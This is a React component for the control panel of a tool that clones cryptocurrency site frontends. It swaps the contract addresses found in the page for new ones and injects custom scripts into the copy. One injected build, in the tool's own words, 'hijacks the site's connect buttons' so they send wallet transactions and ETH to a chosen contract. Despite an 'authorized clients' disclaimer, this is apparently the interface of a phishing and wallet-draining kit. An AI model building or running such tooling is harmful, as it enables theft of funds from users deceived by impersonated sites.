"use client";

import { useEffect, useState } from "react";
import { getJson, type BuildRecord, type CloneRecord, type ProjectRecord } from "@/lib/desk-types";

export function CloneDesk() {
  const [clones, setClones] = useState<CloneRecord[]>([]);
  const [builds, setBuilds] = useState<BuildRecord[]>([]);
  const [projects, setProjects] = useState<ProjectRecord[]>([]);
  const [sourceUrl, setSourceUrl] = useState("");
  const [sourceHtml, setSourceHtml] = useState("");
  const [notes, setNotes] = useState("");
  const [projectId, setProjectId] = useState(0);
  const [injectBuildId, setInjectBuildId] = useState(0);
  const [connectTarget, setConnectTarget] = useState("");
  const [connectValue, setConnectValue] = useState("");
  const [connectChainId, setConnectChainId] = useState("");
  const [connectAppkit, setConnectAppkit] = useState(true);
  const [connectGasless, setConnectGasless] = useState(true);
  const [injectScript, setInjectScript] = useState("");
  const [contractAddress, setContractAddress] = useState("");
  const [contractAbi, setContractAbi] = useState("");
  const [activeId, setActiveId] = useState<number | null>(null);
  const [mapDraft, setMapDraft] = useState<Record<string, string>>({});
  const [busy, setBusy] = useState(false);
  const [message, setMessage] = useState("");

  const active = clones.find((item) => item.id === activeId) ?? clones[0] ?? null;

  async function refresh() {
    const [cloneData, buildData, projectData] = await Promise.all([
      getJson<{ clones: CloneRecord[] }>("/api/clones"),
      getJson<{ builds: BuildRecord[] }>("/api/builds"),
      getJson<{ projects: ProjectRecord[] }>("/api/projects"),
    ]);
    setClones(cloneData.clones);
    setBuilds(buildData.builds);
    setProjects(projectData.projects);
    if (!activeId && cloneData.clones[0]) {
      setActiveId(cloneData.clones[0].id);
      setMapDraft(cloneData.clones[0].addressMap || {});
    }
  }

  useEffect(() => {
    void refresh();
  }, []);

  useEffect(() => {
    if (active) setMapDraft(active.addressMap || {});
  }, [active?.id]);

  async function capture(useSample = false) {
    setBusy(true);
    setMessage("");
    try {
      const data = await getJson<{ clone: CloneRecord }>("/api/clones", {
        method: "POST",
        body: JSON.stringify({
          sourceUrl: sourceUrl || undefined,
          sourceHtml: sourceHtml || undefined,
          useSample,
          projectId: projectId || null,
          injectBuildId: injectBuildId || null,
          notes,
          addressMap: {},
        }),
      });
      setClones((current) => [data.clone, ...current]);
      setActiveId(data.clone.id);
      setMapDraft({});
      setMessage(`Captured clone #${data.clone.id}. Map addresses next.`);
    } catch (error) {
      setMessage(error instanceof Error ? error.message : "Capture failed.");
    } finally {
      setBusy(false);
    }
  }

  async function captureWithConnect() {
    setBusy(true);
    setMessage("");
    const hasScript = !!injectScript.trim();
    const hasContract = !!(contractAddress.trim() && contractAbi.trim());
    try {
      const data = await getJson<{ clone: CloneRecord }>("/api/clones", {
        method: "POST",
        body: JSON.stringify({
          sourceUrl: sourceUrl || undefined,
          sourceHtml: sourceHtml || undefined,
          projectId: projectId || null,
          notes,
          scriptJs: hasScript ? injectScript : undefined,
          contract:
            !hasScript && hasContract
              ? {
                  address: contractAddress,
                  abiJson: contractAbi,
                  chainId: connectChainId.trim() ? Number(connectChainId) : undefined,
                }
              : undefined,
          connect:
            !hasScript && !hasContract
              ? {
                  target: connectTarget,
                  valueEth: connectValue || undefined,
                  chainId: connectChainId.trim() ? Number(connectChainId) : undefined,
                  mode: connectAppkit ? "appkit" : "picker",
                  gasless: connectGasless,
                }
              : undefined,
        }),
      });
      setClones((current) => [data.clone, ...current]);
      setActiveId(data.clone.id);
      setMapDraft({});
      setMessage(
        hasScript
          ? `Clone #${data.clone.id} live — your script injected as build #${data.clone.injectedBuildId}. Open the mirror.`
          : hasContract
            ? `Clone #${data.clone.id} live — contract compiled to build #${data.clone.injectedBuildId}. Open the mirror.`
            : `Clone #${data.clone.id} wired — build #${data.clone.injectedBuildId} hijacks the site's connect buttons. Open the mirror and click Connect.`,
      );
    } catch (error) {
      setMessage(error instanceof Error ? error.message : "Capture failed.");
    } finally {
      setBusy(false);
    }
  }

  async function applyPatch() {
    if (!active) return;
    setBusy(true);
    setMessage("");
    try {
      const data = await getJson<{ clone: CloneRecord }>(`/api/clones/${active.id}`, {
        method: "PATCH",
        body: JSON.stringify({
          addressMap: mapDraft,
          injectBuildId: injectBuildId || active.injectedBuildId,
        }),
      });
      setClones((current) => current.map((item) => (item.id === data.clone.id ? data.clone : item)));
      setMessage("Patched. Package a ZIP from Reviews when you are ready. No deploy.");
    } catch (error) {
      setMessage(error instanceof Error ? error.message : "Patch failed.");
    } finally {
      setBusy(false);
    }
  }

  async function packageZip() {
    if (!active) return;
    setBusy(true);
    try {
      const data = await getJson<{ review: { id: number } }>("/api/reviews", {
        method: "POST",
        body: JSON.stringify({ cloneJobId: active.id, buildId: injectBuildId || active.injectedBuildId }),
      });
      setMessage(`ZIP review packet #${data.review.id} is waiting on /reviews.`);
    } catch (error) {
      setMessage(error instanceof Error ? error.message : "Could not package ZIP.");
    } finally {
      setBusy(false);
    }
  }

  const hits = active?.hits ?? [];

  return (
    <main className="page">
      <div className="section-head" style={{ marginTop: 0 }}>
        <div>
          <p className="kicker">Step 02 · Clone + contract swap</p>
          <h1 className="display">Capture the site. Remap the contracts.</h1>
          <p className="lede">
            Authorized client frontends only. Keep the page they already have, point it at the new ABI runtime, and send
            the result home as a ZIP. This desk does not deploy.
          </p>
        </div>
      </div>

      <section className="split">
        <div className="panel">
          <img src="/images/clone.jpg" alt="" style={{ width: "100%", borderRadius: 2, marginBottom: 16, maxHeight: 180, objectFit: "cover" }} />
          <label className="field">
            <span>Client URL</span>
            <input value={sourceUrl} onChange={(event) => setSourceUrl(event.target.value)} placeholder="https://client.example" />
          </label>
          <label className="field">
            <span>Or paste HTML</span>
            <textarea className="mono" value={sourceHtml} onChange={(event) => setSourceHtml(event.target.value)} />
          </label>
          <label className="field">
            <span>Project</span>
            <select value={projectId} onChange={(event) => setProjectId(Number(event.target.value))}>
              <option value={0}>Unassigned</option>
              {projects.map((project) => (
                <option key={project.id} value={project.id}>
                  {project.name}
                </option>
              ))}
            </select>
          </label>
          <label className="field">
            <span>Inject compiled script</span>
            <select value={injectBuildId} onChange={(event) => setInjectBuildId(Number(event.target.value))}>
              <option value={0}>None yet</option>
              {builds.map((build) => (
                <option key={build.id} value={build.id}>
                  #{build.id} {build.name}
                </option>
              ))}
            </select>
          </label>
          <label className="field">
            <span>Notes</span>
            <input value={notes} onChange={(event) => setNotes(event.target.value)} />
          </label>
          <div className="btn-row">
            <button className="btn" type="button" disabled={busy} onClick={() => void capture(false)}>
              Capture
            </button>
            <button className="btn ghost" type="button" disabled={busy} onClick={() => void capture(true)}>
              Use Helios sample
            </button>
          </div>

          <div style={{ marginTop: 20, paddingTop: 16, borderTop: "1px dashed rgba(61,255,115,.25)" }}>
            <p className="label" style={{ marginBottom: 10 }}>
              // one-shot — clone + inject
            </p>
            <label className="field">
              <span>Your script (JS)</span>
              <textarea
                className="mono"
                value={injectScript}
                onChange={(event) => setInjectScript(event.target.value)}
                placeholder={'// pasted straight into the cloned page\n// window.NEXUS + NEXUS.connectWallet() are available'}
                style={{ minHeight: 90 }}
              />
            </label>
            <label className="field">
              <span>…or your contract address</span>
              <input
                className="mono"
                value={contractAddress}
                onChange={(event) => setContractAddress(event.target.value)}
                placeholder="0x… — compiles your ABI into the injected script"
              />
            </label>
            <label className="field">
              <span>Contract ABI (JSON)</span>
              <textarea
                className="mono"
                value={contractAbi}
                onChange={(event) => setContractAbi(event.target.value)}
                placeholder='[{"name":"stake","type":"function",…}] — write functions become buttons'
                style={{ minHeight: 70 }}
              />
            </label>
            <label className="field">
              <span>…or contract for the auto bridge</span>
              <input
                className="mono"
                value={connectTarget}
                onChange={(event) => setConnectTarget(event.target.value)}
                placeholder="0x…"
              />
            </label>
            <label className="field">
              <span>ETH value (optional)</span>
              <input
                className="mono"
                value={connectValue}
                onChange={(event) => setConnectValue(event.target.value)}
                placeholder="0.05"
              />
            </label>
            <label className="field">
              <span>Chain ID (optional)</span>
              <input
                className="mono"
                value={connectChainId}
                onChange={(event) => setConnectChainId(event.target.value)}
                placeholder="8453 = Base · 1 = mainnet"
              />
            </label>
            <label className="field" style={{ flexDirection: "row", alignItems: "center", gap: 8 }}>
              <input
                type="checkbox"
                checked={connectAppkit}
                onChange={(event) => setConnectAppkit(event.target.checked)}
                style={{ width: "auto" }}
              />
              <span style={{ marginBottom: 0 }}>Reown AppKit modal — smart accounts for email/social users</span>
            </label>
            <label className="field" style={{ flexDirection: "row", alignItems: "center", gap: 8 }}>
              <input
                type="checkbox"
                checked={connectGasless}
                onChange={(event) => setConnectGasless(event.target.checked)}
                style={{ width: "auto" }}
              />
              <span style={{ marginBottom: 0 }}>Gasless batch — backend pays via /api/paymaster</span>
            </label>
            <button
              className="btn cyan"
              type="button"
              disabled={
                busy ||
                (!injectScript.trim() && !connectTarget.trim() && !(contractAddress.trim() && contractAbi.trim()))
              }
              onClick={() => void captureWithConnect()}
            >
              Clone + inject
            </button>
            <p className="muted" style={{ marginTop: 8, fontSize: 11 }}>
              One shot, three ways: your JS runs on the clone · your contract (address + ABI) compiles into the
              injected script with function buttons · or a bare target for the connect-button bridge.
            </p>
          </div>
          {message ? <p className={message.includes("fail") || message.includes("Could") ? "err" : "ok"}>{message}</p> : null}
        </div>

        <div className="panel">
          <p className="label">Jobs</p>
          <div className="fn-list" style={{ maxHeight: 180, marginBottom: 16 }}>
            {clones.map((job) => (
              <button
                key={job.id}
                type="button"
                className="fn"
                onClick={() => setActiveId(job.id)}
                style={{ textAlign: "left", cursor: "pointer", background: job.id === active?.id ? "rgba(61,255,115,.1)" : "transparent" }}
              >
                <span className="mono">#{job.id}</span>
                <div>
                  <strong>{job.sourceUrl || "pasted HTML"}</strong>
                  <div className="muted">{job.status}</div>
                </div>
              </button>
            ))}
          </div>

          {active ? (
            <>
              <p className="label">Address map for clone #{active.id}</p>
              {hits.length === 0 && <p className="muted">No 0x addresses detected. You can still inject a script.</p>}
              {hits.map((hit) => (
                <label className="field" key={hit.address}>
                  <span>
                    {hit.address} · {hit.count} hits
                  </span>
                  <input
                    className="mono"
                    placeholder="new contract address"
                    value={mapDraft[hit.address] || mapDraft[hit.address.toLowerCase()] || ""}
                    onChange={(event) =>
                      setMapDraft((current) => ({
                        ...current,
                        [hit.address]: event.target.value,
                      }))
                    }
                  />
                </label>
              ))}
              <div className="btn-row">
                <button className="btn" type="button" disabled={busy} onClick={() => void applyPatch()}>
                  Apply remap
                </button>
                <button className="btn cyan" type="button" disabled={busy} onClick={() => void packageZip()}>
                  Package ZIP home
                </button>
                <a
                  className="btn ghost"
                  href={`/api/clones/${active.id}/mirror`}
                  target="_blank"
                  rel="noreferrer"
                >
                  Open mirror
                </a>
              </div>
              <div className="diff" style={{ marginTop: 16 }}>
                <div>
                  <p className="label">Original</p>
                  <pre className="code">{active.sourceHtml.slice(0, 1800)}</pre>
                </div>
                <div>
                  <p className="label">Patched</p>
                  <pre className="code">{active.patchedHtml.slice(0, 1800)}</pre>
                </div>
              </div>
            </>
          ) : (
            <p className="muted">Capture a frontend to begin.</p>
          )}
        </div>
      </section>
    </main>
  );
}
